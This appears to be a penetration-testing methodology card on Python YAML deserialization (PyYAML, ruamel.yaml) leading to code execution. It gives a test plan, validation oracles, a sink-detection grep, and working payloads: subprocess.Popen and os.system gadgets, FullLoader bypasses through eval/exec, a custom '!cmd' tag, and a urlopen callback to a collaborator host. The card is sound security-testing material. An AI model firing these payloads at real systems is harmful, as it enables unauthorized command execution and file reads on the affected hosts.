# Python YAML Deserialization to RCE (PyYAML / ruamel.yaml)

`pentesting-web/deserialization/python-yaml-deserialization.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/python-yaml-deserialization.md)

> When a YAML loader resolves Python-specific tags, parsing attacker-controlled YAML is effectively pickle.load() and yields arbitrary code/command execution.

## Fire when you see (fingerprints)
- App ingests user-supplied YAML (config upload, import feature, API body)
- Code uses yaml.load() / yaml.unsafe_load() / Loader=yaml.Loader|UnsafeLoader|FullLoader
- PyYAML < 5.4 pinned in requirements/vendored/appliance/Docker image
- ruamel.yaml with YAML(typ='unsafe')
- Custom tags registered: yaml.add_constructor / add_multi_constructor / yaml.YAMLObject subclass / yaml_loader = yaml.SafeLoader with app tags like !ENV !include !func !cmd


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a YAML sink reachable with attacker input — a config/import upload or API body that accepts YAML (content-type `application/x-yaml`, `.yml`), or greybox source showing `yaml.load`/`unsafe_load`/`Loader=`/`add_constructor`/`YAML(typ='unsafe')` (grep in Detection) · *expect:* attacker-controlled bytes reach a YAML parse · *→* pass: P1 · fail: no YAML sink, stop.
- [P0.2] controlled account; proxy on; stand up an OOB collaborator; baseline a normal valid-YAML submit — capture response + round-trip timing.

**P1 · Surface mapping**
- [P1.1] enumerate YAML entry points — config/import upload, API request bodies, webhook/template/`!ENV`-style fields; note content-type per sink.
- [P1.2] greybox: per sink map the loader (`safe_load`/`full_load`/`unsafe_load`/`Loader=…`) and any registered custom tags (`!ENV !include !func !cmd`) via the rg in Detection; pin the PyYAML version (<5.4 = FullLoader-bypassable).

**P2 · Detection probes**
- [P2.1] *do:* loader-class oracle — submit the benign python-tag doc `!!python/object/apply:builtins.range [1,10,1]` · *expect:* `ConstructorError` / "could not determine a constructor for the tag" → safe/full loader; silent accept or a reconstructed-object echo → unsafe sink · *→* pass (unsafe): P3 · fail (error): P2.2.
- [P2.2] *do:* FullLoader-bypass / custom-tag oracle — if PyYAML 5.1-5.3.1, submit a `!!python/object/new` gadget (see Payloads); if app tags exist, submit `result: !cmd "id"`-style · *expect:* accepted where `apply` was rejected = FullLoader bypass or app-gadget sink live · *→* pass: P3 · fail: class blocked here.

**P3 · Confirmation**
- [P3.1] *do:* deterministic blind confirm — baseline normal doc vs one doc differing ONLY by an appended `!!python/object/apply:time.sleep [5]` · *expect:* the sleep variant's response delayed ~5s, baseline not = code execution proven · floor: short bounded sleep on your own submission only — never a long/looping gadget (no DoS) · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] OOB confirm — swap the gadget for `urllib.request.urlopen('http://<collab>')` (see Payloads) · *expect:* DNS/HTTP hit on your collaborator = RCE proven without touching host state.
- [P4.2] bounded capability proof — run one read-only command (`os.system('id')` / `subprocess.Popen(['id'])`) or read one benign file (`open('/etc/hostname').read()`) surfaced via OOB/error · *expect:* command output / file contents returned or exfil'd · floor: single read-only command, stop at one-record proof; NO destructive commands, NO third-party secrets/PII — `id`/hostname is the ceiling of what to touch.

**P5 · Escalation & chaining**
- [P5.1] name ceiling + chains — demonstrated RCE on the app host; chain to Python pickle deserialization (sibling sink) and cite CVE-2020-14343; if the loader is reached via an attacker-influenced config fetch, note the SSRF/upload pivot. Keep PoC benign.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline doc + payload doc + the single changed line (sleep→urlopen→id gadget) + before/after (timing delta, or collaborator hit with timestamp) + raw req/resp + collaborator log + screenshot/HAR. Run the 8-gate. Severity = demonstrated ceiling (timing-only = RCE-confirmed but weaker evidence; OOB/command output = full weight).

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (e.g. `safe_load` with no custom tags → refuted here; PyYAML ≥5.4 FullLoader rejects `new` → blocked) + loader+version evidence to this card's `## Live results` and engagement memory (refutations first-class).


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator replays the YAML submit and observes EITHER a **reproducible timing delta** from a bounded `!!python/object/apply:time.sleep [N]` (sleep variant delayed, baseline not) OR a **unique-token OOB callback** (`urllib.request.urlopen('http://<uniq>.<oast>')`) OR **benign per-engine command output / one benign file marker** — each fires only with the gadget doc, never the valid-YAML baseline.
- **Success shapes:** loader-class oracle — `!!python/object/apply:builtins.range [1,10,1]` → `ConstructorError` / "could not determine a constructor for the tag" = safe_load/modern FullLoader (blocked); silent reconstruction = unsafe sink. `unsafe_load`/`Loader`/`UnsafeLoader` reconstruct `apply`; **PyYAML 5.1–5.3.1 FullLoader** accepts `!!python/object/new` (tuple/map/`eval`, type, str+Warning/`exec`) where `apply` was removed; **SafeLoader + app constructor** (`!cmd`/`!ENV`/`!include`/`!func`) still reaches `os.popen`/imports/file-reads; `ruamel.yaml YAML(typ='unsafe')` == unsafe. Exec output: Linux `uid=`/`gid=` from `os.system`/`subprocess.Popen(['id'])`, or `open('/etc/hostname').read()` contents. A `ConstructorError` on a safe loader with no custom tags is a true negative (record the loader + version).
- **Benign proof (floor):** one short bounded sleep on your own submission (no long/looping gadget = no DoS), or one OAST callback with the unique token, or one read-only command (`id`) / one benign file (`/etc/hostname`). Stop at the single proof — no destructive command, no third-party secrets/PII.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — code/command execution on the app host as its identity (timing-only = RCE-confirmed but weaker evidence; OOB / command output = full weight). Authenticated-only input is still Critical impact; the precondition is recorded, not discounted. `unreached` where `safe_load` with no custom tags / PyYAML ≥5.4 rejects the gadget.
- **Fallback:** clean deterministic oracle (timing delta + OOB callback + per-engine command/file marker).

**Dedup:** per-input · key = each YAML parse sink (host + route-template + the field/content-type + loader) is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Loader behaviour: safe_load/SafeLoader = std types only; full_load/FullLoader rejects python tags in modern PyYAML (bypassable <5.4); unsafe_load/Loader = RCE sink
- Blind confirm with a delay gadget: !!python/object/apply:time.sleep [2]
- OOB confirm swapping gadget for urllib.request.urlopen / subprocess / os.system
- Grep sinks: rg 'yaml\.(load|full_load|unsafe_load)|Loader=yaml\.(Loader|UnsafeLoader|FullLoader)|add_(multi_)?constructor|YAML\(typ=.unsafe.\)'


## Exploitation
- unsafe_load reconstructs arbitrary python tags: !!python/object/apply:subprocess.Popen / os.system -> command execution
- Craft via __reduce__ class dumped with yaml.dump (returns (subprocess.Popen,('ls',)))
- PyYAML 5.1-5.3.1 FullLoader bypass via !!python/object/new (apply was removed but new still executes)
- Custom-constructor sink: even safe_load reaches file reads/imports/callable resolution/OS exec if app registers !cmd etc. (os.popen in constructor)


## Escalation
- time.sleep -> swap to subprocess/os.system for full RCE
- Read arbitrary files via gadget chains (open('flag.txt').read())


## Bypasses
- FullLoader (PyYAML 5.1-5.3.1) bypass with !!python/object/new tuple/map/type gadgets
- safe_load bypass when application registers custom constructors/tags (application gadget, not a PyYAML bug)


## Payloads
```
!!python/object/apply:time.sleep [2]
!!python/object/apply:subprocess.Popen - ls
FullLoader bypass: !!python/object/new:tuple [!!python/object/new:map [!!python/name:eval, ["__import__('os').system('id')"]]]
!!python/object/new:str state: !!python/tuple ['print(exec(...))', !!python/object/new:Warning state: {update: !!python/name:exec}]
custom tag: result: !cmd "id"  (with SafeLoader add_constructor('!cmd',os.popen...))
```


## Tools
- peas.py (j0lt-github python-deserialization-attack-payload-generator) - Pickle/PyYAML/jsonpickle/ruamel.yaml payloads


## Notes
- PyYAML 5.4 moved arbitrary python tags to UnsafeLoader and modern yaml.load() requires explicit Loader
- ruamel.yaml YAML(typ='unsafe') == unsafe PyYAML loader; docs deprecate it for typ='full'
- Bug class persists wherever old PyYAML stays installed or FullLoader is used on untrusted YAML


## Related
- Python pickle deserialization
- JSON XML YAML hacking
- CVE-2020-14343
